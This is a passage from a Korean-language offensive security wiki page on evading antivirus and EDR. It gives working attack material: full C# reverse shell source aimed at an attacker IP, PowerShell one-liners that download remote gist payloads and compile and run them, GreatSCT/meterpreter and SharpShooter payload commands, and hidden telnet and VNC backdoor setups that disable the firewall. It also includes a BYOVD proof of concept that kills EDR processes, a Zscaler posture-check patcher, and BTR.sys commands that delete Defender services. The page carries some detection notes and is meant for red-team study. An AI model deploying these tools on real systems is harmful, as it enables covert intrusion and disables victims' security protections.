이는 투명한 재컴파일이 아닙니다. NativeAOT-WASI에는 Windows 지향 BCL 기능이 없거나 일부 기능이 달라져 있으며, wasm32 게스트는 일반적으로 4바이트 포인터 슬롯을 할당하는 반면 x64 API는 8바이트 포인터를 반환할 수 있습니다. WasmForge는 다음과 같은 생성 계층으로 두 문제를 해결합니다.<sup>[[44]](#references)</sup>

1. 소스 패처는 AOT에 특화된 의미 차이를 보정하고, 지원되지 않는 레지스트리, 파이프, WMI, ID, 디렉터리 서비스, 파일 버전, LSA 및 유사한 호출을 `Wf*` 헬퍼로 리디렉션합니다.
2. P/Invoke 스캐너는 NativeAOT `DirectPInvoke` 매핑을 생성하므로 `[DllImport]` 호출이 게스트 내부에서 선언된 DLL을 동적으로 로드하는 대신 링크된 C 브리지 심볼에 바인딩됩니다.
3. 호스트를 가리키는 포인터는 C#에서 `ulong`, C에서 `uint64_t`를 사용합니다. 일반 디스패처는 호출을 호스트의 Win32 핸들러로 전달하고, `out8_mask`는 상위 절반을 보존해야 하는 실제 8바이트 출력 슬롯을 표시합니다. 표시되지 않은 wasm32 형태의 출력에는 스냅샷/복원 보호를 적용해 x64 쓰기가 인접한 4바이트를 손상시키지 않도록 합니다.
4. 전용 호스트 브리지는 일반 시스템 호출 디스패치에 맞지 않는 작업을 처리합니다. 예를 들면 LSA 티켓 캐시 접근, 구조화된 결과를 반환하는 Kerberos/BCrypt 작업, TCP KDC 트래픽, LDAP 쿼리 등이 있습니다.

예를 들어 `version.dll!VerQueryValueW` 래퍼는 호스트 주소 네 개를 전달하고 비트 2와 3(`0xC`)을 설정합니다. 값 포인터와 길이가 8바이트 출력 슬롯이기 때문입니다. 래퍼 자체는 일반적인 형태로 유지되며 DLL 이름, 내보내기 이름, 인수, 마스크를 `wf_call_v2`에 전달합니다. 호스트가 포인터를 변환하고 네이티브 API를 호출합니다.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>제한 사항 및 탐지 단서

리플렉션을 많이 사용하는 코드, 동적 어셈블리 로드, 임의의 네이티브 콜백, WASM 메모리로 반환되는 복잡한 x64 구조체는 여전히 도구별 패치가 필요하거나 아예 실패할 수 있습니다. 일반 WASI Preview 2 소켓이 아무 작업도 하지 않는 스텁으로 연결될 수도 있으므로, 지원되는 도구는 프로토콜별 호스트 심을 사용합니다. 기능이 동등하다고 가정하지 말고 각 명령을 네이티브 빌드와 비교해 검증하세요.<sup>[[44]](#references)[[45]](#references)</sup>

이 기법은 페이로드를 보이지 않게 만드는 대신 텔레메트리의 양상을 바꿉니다. 탐지 단서는 WASM 모듈을 포함하거나 메모리에 생성하는 PE, Wazero와 유사한 런타임 동작, 비정상적인 호스트/게스트 메모리 할당 및 복사, 일반적인 직접 Win32 디스패치, 서명 및 PE 리소스의 이상 징후, 그리고 그에 따른 API 호출과 네트워크 트래픽으로 옮겨갈 수 있습니다. 따라서 CLR 로드, AMSI 또는 .NET ETW 이벤트가 없다는 사실을 프로세스가 정상이라는 증거로 간주해서는 안 됩니다.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>다른 프로그래밍 언어 사용

[**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins)에서 제안한 것처럼, 침해된 시스템이 공격자가 제어하는 SMB 공유에 설치된 인터프리터 환경에 접근할 수 있도록 하면 **다른 언어로 악성 코드를 실행할 수 있습니다**.

SMB 공유의 인터프리터 바이너리 및 환경에 접근할 수 있도록 하면 침해된 시스템의 메모리에서 이러한 언어로 **임의의 코드를 실행할 수 있습니다** .

저장소 설명에 따르면 Defender는 여전히 스크립트를 검사하지만 Go, Java, PHP 등을 활용하면 **정적 시그니처를 우회할 유연성이 커집니다**. 이들 언어로 작성한 난독화되지 않은 리버스 셸 스크립트를 무작위로 시험한 결과 성공한 것으로 나타났습니다.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>정적 분석 회피를 위한 WebAssembly 재호스팅

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## <span class="translation-source-anchor" id="tokenstomping"></span>토큰 스톰핑

토큰 스톰핑은 EDR이나 AV 같은 보안 제품의 액세스 토큰을 조작합니다. 토큰의 권한을 낮추면 프로세스는 계속 실행되면서도 권한이 필요한 검사나 수정 작업을 수행하지 못하게 할 수 있습니다.

이를 방지하려면 Windows가 외부 프로세스가 보안 프로세스 토큰의 핸들을 얻지 못하도록 **차단할 수 있습니다** .

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>신뢰할 수 있는 소프트웨어 사용

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Chrome 원격 데스크톱

[**이 블로그 게시물**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)에 설명된 것처럼, 피해자의 PC에 Chrome 원격 데스크톱을 배포한 다음 이를 이용해 PC를 장악하고 지속성을 유지하는 것은 쉽습니다:<sup>[[35]](#references)</sup>
1. https://remotedesktop.google.com/,에서 다운로드하고 "SSH를 통해 설정"을 클릭한 다음, Windows용 MSI 파일을 클릭해 다운로드합니다.
2. 피해자 PC에서 설치 프로그램을 무음으로 실행합니다(관리자 권한 필요): `msiexec /i chromeremotedesktophost.msi /qn`
3. Chrome 원격 데스크톱 페이지로 돌아가서 다음을 클릭합니다. 그러면 마법사에서 승인을 요청합니다. 계속하려면 승인 버튼을 클릭합니다.
4. 제공된 명령을 필요한 부분을 수정해 실행합니다: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (`--pin` 매개변수는 GUI를 사용하지 않고 PIN을 설정합니다).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>고급 회피

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

회피는 매우 복잡한 주제입니다. 때로는 단일 시스템에서 여러 종류의 원격 측정 데이터를 고려해야 하므로, 성숙한 환경에서 완전히 탐지되지 않는 것은 사실상 불가능합니다.

상대하는 환경마다 고유한 강점과 약점이 있습니다.

고급 회피 기법의 기초를 다지려면 [@ATTL4S](https://twitter.com/DaniLJ94)의 이 발표를 꼭 시청해 보시기 바랍니다.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

회피 심층 방어에 관한 [@mariuszbit](https://twitter.com/mariuszbit)의 발표도 훌륭합니다.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**기존 기법**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Defender가 악성으로 판단하는 부분 확인**

[**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck)를 사용하면 **바이너리의 일부를 제거해 가면서** **Defender가 악성으로 판단하는 부분**을 찾아내고 해당 부분을 분리할 수 있습니다.\
같은 **기능을 하는 또 다른 도구는** [**avred**](https://github.com/dobin/avred)이며, [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)에서 웹 서비스를 제공합니다.

### <span class="translation-source-anchor" id="telnet-server"></span>**텔넷 서버**

Windows 10 이전 버전의 Windows에는 관리자 권한으로 다음을 실행해 설치할 수 있는 **텔넷 서버**가 포함되어 있었습니다.

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

시스템 시작 시 **시작**하도록 설정하고 지금 **실행**합니다:

```bash
sc config TlntSVR start= auto obj= localsystem
```

**텔넷 포트를 변경** (은닉)하고 방화벽을 비활성화합니다:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

다음에서 다운로드합니다: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (설치 프로그램이 아니라 bin 다운로드를 사용합니다)

**호스트에서**: _**winvnc.exe**_ 를 실행하고 서버를 구성합니다:

- _트레이 아이콘 비활성화_ 옵션을 활성화합니다.
- _VNC 비밀번호_ 에 비밀번호를 설정합니다.
- _보기 전용 비밀번호_ 에 비밀번호 설정

바이너리 _**winvnc.exe**_ 와 **새로** 생성된 파일 _**UltraVNC.ini**_ 을 **피해자**의 내부로 이동합니다

#### <span class="translation-source-anchor" id="reverse-connection"></span>**역방향 연결**

**공격자**는 **호스트**에서 바이너리 `vncviewer.exe -listen 5900`을 **실행**하여 역방향 **VNC 연결**을 받을 수 있도록 **준비**합니다. 그런 다음 **피해자** 시스템에서 winvnc 데몬을 시작합니다 `winvnc.exe -run` 그리고 실행합니다 `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**경고:** 은밀성을 유지하려면 몇 가지 작업을 하지 않아야 합니다

- 이미 실행 중이라면 `winvnc`를 시작하지 마세요. [팝업](https://i.imgur.com/1SROTTl.png)이 표시됩니다. `tasklist | findstr winvnc`로 실행 중인지 확인하세요
- 같은 디렉터리에 `UltraVNC.ini`가 없는 상태로 `winvnc`를 시작하지 마세요. [구성 창](https://i.imgur.com/rfMQWcf.png)이 열립니다
- 도움말을 보려고 `winvnc -h`를 실행하지 마세요. [팝업](https://i.imgur.com/oc18wcu.png)이 표시됩니다

### GreatSCT

다음에서 다운로드하세요: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

GreatSCT 내부:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

이제 `msfconsole -r file.rc`로 **리스너를 시작**하고 다음을 사용해 **XML 페이로드**를 **실행**합니다:

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**현재 Defender는 프로세스를 매우 빠르게 종료합니다.**

인라인으로 컴파일하는 대신 미리 컴파일된 .NET DLL에서 로드하는 MSBuild 작업은 [MSBuild 미리 컴파일된 .NET 작업](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks)을 참조하세요.

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>직접 역방향 셸 컴파일하기

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>첫 번째 C# 역방향 셸

다음 명령으로 컴파일합니다:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

다음과 같이 사용합니다:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>C# 컴파일러 사용

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

자동 다운로드 및 실행:

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

C# 난독화 도구 목록: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Python을 사용한 빌드 인젝터 예시:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>기타 도구

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>더 보기

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>취약한 드라이버 직접 사용(BYOVD) – 커널 공간에서 AV/EDR 종료

Storm-2603은 랜섬웨어를 배포하기 전에 엔드포인트 보호 기능을 비활성화하기 위해 **Antivirus Terminator**라는 작은 콘솔 유틸리티를 활용했습니다. 이 도구는 **취약하지만 서명된 자체 드라이버**를 가져와 이를 악용해, Protected-Process-Light(PPL) AV 서비스조차 차단할 수 없는 권한 있는 커널 작업을 수행합니다.<sup>[[12]](#references)</sup>

핵심 요점
1. **서명된 드라이버**: 디스크에 저장되는 파일은 `ServiceMouse.sys`이지만, 실제 바이너리는 Antiy Labs의 “System In-Depth Analysis Toolkit”에 포함된 정식 서명 드라이버 `AToolsKrnl64.sys`입니다. 드라이버에 유효한 Microsoft 서명이 있으므로 드라이버 서명 적용(DSE)이 활성화된 경우에도 로드됩니다.
2. **서비스 설치**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   첫 번째 줄은 드라이버를 **커널 서비스**로 등록하고, 두 번째 줄은 드라이버를 시작하여 사용자 영역에서 `\\.\ServiceMouse`에 접근할 수 있게 합니다.
3. **드라이버가 노출하는 IOCTL**
   | IOCTL 코드 | 기능                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | PID로 임의의 프로세스 종료(Defender/EDR 서비스 종료에 사용) |
   | `0x990000D0` | 디스크에서 임의의 파일 삭제 |
   | `0x990001D0` | 드라이버 언로드 및 서비스 제거 |

   최소 C 개념 증명:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **작동하는 이유**: BYOVD는 사용자 모드 보호를 완전히 우회합니다. 커널에서 실행되는 코드는 PPL/PP, ELAM 또는 기타 강화 기능과 관계없이 *보호된* 프로세스를 열고 종료하거나 커널 객체를 변조할 수 있습니다.

탐지 / 완화
•  Microsoft의 취약한 드라이버 차단 목록(`HVCI`, `Smart App Control`)을 활성화하여 Windows가 `AToolsKrnl64.sys`를 로드하지 못하게 합니다.
•  새 *커널* 서비스가 생성되는지 모니터링하고, 드라이버가 누구나 쓸 수 있는 디렉터리에서 로드되거나 허용 목록에 없는 경우 경고를 발생시킵니다.
•  사용자 모드에서 사용자 지정 디바이스 개체의 핸들이 열린 뒤 의심스러운 `DeviceIoControl` 호출이 발생하는지 감시합니다.

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>디스크에 저장된 바이너리 패치로 Zscaler Client Connector의 상태 검사 우회

Zscaler의 **Client Connector**는 디바이스 상태 규칙을 로컬에서 적용하고, 결과를 다른 구성 요소에 전달하기 위해 Windows RPC에 의존합니다. 설계상의 취약점 두 가지로 인해 완전한 우회가 가능합니다:

1. 상태 평가는 **전적으로 클라이언트 측에서** 이루어집니다(서버에는 불리언 값이 전송됩니다).
2. 내부 RPC 엔드포인트는 연결 중인 실행 파일이 **Zscaler에서 서명한 파일인지**만 확인합니다(`WinVerifyTrust` 사용).<sup>[[11]](#references)</sup>

**디스크에 있는 서명된 바이너리 네 개를 패치하면** 두 메커니즘을 모두 무력화할 수 있습니다:

| 바이너리 | 원래 로직을 패치한 결과 | 결과 |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | 항상 `1`을 반환하므로 모든 검사가 규정을 준수하는 것으로 처리됩니다 |
| `ZSAService.exe` | `WinVerifyTrust` 간접 호출 | NOP 처리 ⇒ 어떤 프로세스든(서명되지 않은 프로세스도) RPC 파이프에 바인딩할 수 있습니다 |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | `mov eax,1 ; ret`로 대체됨 |
| `ZSATunnel.exe` | 터널의 무결성 검사 | 조기 종료 처리됨 |

최소 패처 발췌:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

원본 파일을 교체하고 서비스 스택을 다시 시작한 후:

* 상태 검사 **모두** **녹색/규정 준수**로 표시됩니다.
* 서명되지 않았거나 수정된 바이너리도 명명된 파이프 RPC 엔드포인트(예: `\\RPC Control\\ZSATrayManager_talk_to_me`)를 열 수 있습니다.
* 침해된 호스트는 Zscaler 정책에 정의된 내부 네트워크에 제한 없이 액세스할 수 있습니다.

이 사례 연구는 순전히 클라이언트 측에서 이루어지는 신뢰 결정과 단순한 서명 검사가 몇 바이트만 패치해도 무력화될 수 있음을 보여 줍니다.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Microsoft Defender `BTR.sys` 신뢰 기능 악용

Defender의 **부팅 시 제거** 드라이버는 기존 BYOVD의 유용한 반례입니다. `BTR.sys`는 메모리 손상 버그도 IOCTL 인터페이스도 없는, Microsoft가 서명한 정식 복구 구성 요소입니다. 관리자 액세스 권한과 `SeLoadDriverPrivilege`를 얻은 후, 공격자는 대신 해당 드라이버의 비공개 복구 트랜잭션을 위조해 의도된 Ring-0 파일/레지스트리 작업을 수행할 수 있습니다. 이는 **최초 침투나 권한 상승이 아니라, 침해 후 AV/EDR 무력화를 위한 기법**이며, 눈에 띄는 타사 드라이버를 가져오는 대신 대상 자체의 `MpEngine.dll` `BOOTTIMETOOL` 리소스에서 드라이버를 추출할 수 있습니다.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>일회성 드라이버 준비

Defender는 일반적으로 리소스를 임의의 `[a-z]{8}.sys` 파일로 저장하고 이름이 비슷한 커널 서비스를 등록합니다. `DriverEntry`는 서비스의 `Args` 값을 읽고, 참조된 NTFS ADS를 열어 작업 목록을 복호화하고 유효성을 검사한 다음, 피드백을 기록하고, 실행이 성공하면 `0xC0000056`(`STATUS_DELETE_PENDING`)을 반환하여 드라이버가 상주 상태로 남지 않고 언로드되도록 합니다. 위조된 서비스에는 다음과 같은 특징적인 값이 있습니다.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

`:changelist` 스트림에는 RC4로 암호화된 블롭 하나가 들어 있습니다. 분석된 빌드에서는 고정된 256바이트 키를 재사용하므로 암호화는 권한 부여 경계가 아닙니다. 유효한 평문은 24바이트 전역 헤더(`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, 헤더 CRC 및 페이로드에서 파생된 트랜잭션 ID)로 시작하며, 그 뒤에 널 종료 UTF-16 피드백 경로와 개수 제한이 없는 항목이 이어집니다. 각 항목은 16바이트 헤더(`DataSize`, `Action`, `HeaderCRC`, `DataCRC`)와 작업별 데이터로 구성되며, 데이터 끝에는 **정확히 4개의 NUL 바이트**가 붙습니다. 각 헤더/데이터 영역은 CRC-32 다항식 `0xEDB88320`, 초기 상태 `0xFFFFFFFF`, **최종 XOR 없음** (`~CRC32`)을 사용해 독립적으로 검사되며, CRC 상태는 영역마다 초기화됩니다.<sup>[[36]](#references)[[37]](#references)</sup>

허용되는 작업 ID는 다음 커널 기본 기능을 제공합니다.<sup>[[36]](#references)[[37]](#references)</sup>

| ID | 항목 데이터 | 결과 |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | 잠긴 파일을 포함한 파일 삭제 |
| 2 | `[UTF-16 path]` | 비어 있는 디렉터리 제거 |
| 3 | `[Flags][source][destination]` | 공격자가 지정한 보호 경로로 파일 이동; 대상 경로가 비어 있으면 삭제 |
| 4 | `[Flags][key path]` | 레지스트리 키 재귀적으로 삭제 |
| 5 | `[Flags][key path + "\\" + value]` | 레지스트리 값 삭제 |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | 레지스트리 값을 만들거나 업데이트하고, 없는 키 경로 생성 |

작업 5와 6에서 전송 형식의 키/값 구분자는 **연속된 백슬래시 두 개**입니다. 일반적인 형식의 경로는 올바르게 분리되지 않습니다. 피드백 파일은 대체로 요청 내용을 그대로 반영하지만, 각 항목 데이터의 처음 4바이트는 해당 항목의 결과 `NTSTATUS`로 바뀝니다. 선행 플래그 필드가 없는 작업 1과 2에서는 BTR이 경로를 뒤쪽의 예약된 4바이트로 옮겨 상태 코드를 위한 공간을 마련합니다.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>`BTR_CLI` 워크플로 및 초기 부팅 구간

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI)는 전체 절차를 구현합니다. 로컬 Defender에서 `BTR.sys`를 추출하고, `<random>.sys:changelist`와 피드백 스트림을 만든 다음, 연결된 작업을 직렬화하고 체크섬을 계산해 암호화하며, 서비스 레지스트리 키를 직접 만든 뒤, `NtLoadDriver`를 호출해 `-trigger now`를 실행하거나 `-trigger boot`의 경우 시스템 시작 드라이버로 남겨 둡니다. 레지스트리에 직접 스테이징하면 일반 SCM `CreateServiceW` 경로를 우회하므로 서비스 설치 이벤트 ID 7045가 **발생하지 않습니다** . 부팅 시 실행되는 아티팩트는 나중에 `BTR_CLI.exe -cleanup <service_name>`으로 제거할 수 있습니다.<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0`은 사용할 수 없습니다. BTR이 스토리지 스택과 `SystemRoot` 링크가 준비되기 전에 `DriverEntry`에서 파일 I/O를 수행하기 때문입니다. 대신 `Start=1`과 우선순위가 높은 `Boot Bus Extender` 그룹을 사용하면 Phase 1에서 실행됩니다: NTFS는 사용할 수 있지만, 시스템 시작 보안 드라이버와 사용자 모드 EDR 서비스 다수는 아직 초기화되지 않았습니다. `WdFilter`와 같은 부팅 시작 필터는 이미 로드되었을 수 있지만, BTR은 다음 시작 전에 해당 바이너리나 서비스 구성을 제거할 수 있으며 SCM이 서비스 실행 파일을 시작하기 전에 삭제할 수도 있습니다. ELAM으로도 이 공백을 메울 수 없습니다. BTR은 부팅 시작 평가 이후에 실행되며 유효한 Microsoft 서명을 보유하기 때문입니다.<sup>[[36]](#references)</sup>

여러 작업이 하나의 트랜잭션에서 실행됩니다. PoC는 하드 코딩된 `\SystemRoot\Temp\BootClean.log`에 Action 1을 앞에 추가합니다. BTR은 이 로그를 생성한 다음 자체 삭제 요청을 처리하고 언로드되기 전에 로그를 제거합니다. 이렇게 하면 증거를 줄일 수 있으며, `<random>.sys:<random>.dat`에 피드백을 저장하면 드라이버와 두 스트림을 함께 제거할 수 있습니다.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>탐지 신호가 강한 상관관계

서명만 확인하는 규칙이나 Microsoft 취약 드라이버 차단 목록으로는 의도된 BTR 기능의 악용을 막을 수 없습니다. 합법적인 Defender 계보와 임의의 실행기를 구분하면서 다음과 같은 동작 상관관계를 우선적으로 활용하세요.<sup>[[36]](#references)</sup>

